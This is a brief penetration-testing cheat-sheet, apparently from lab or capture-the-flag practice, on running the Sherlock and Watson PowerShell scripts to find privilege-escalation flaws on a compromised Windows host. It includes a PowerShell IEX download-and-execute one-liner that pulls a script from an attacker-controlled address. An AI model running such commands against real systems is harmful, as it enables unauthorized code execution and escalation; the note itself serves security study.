## Goals
* ENUMERATE FOR Vuln and CVE using PowerShell inside the target
* https://github.com/rasta-mouse/Sherlock
* NEWER version: **https://github.com/rasta-mouse/Watson**

## Sample usage
* Should already in PS Shell
* **Put `Find-AllVulns` at the end of Sherlock.ps1**
* In PS Shell, to download and invoke: PS > IEX(New-Object Net.Webclient).downloadString('http://10.10.14.4/Sherlock.ps1')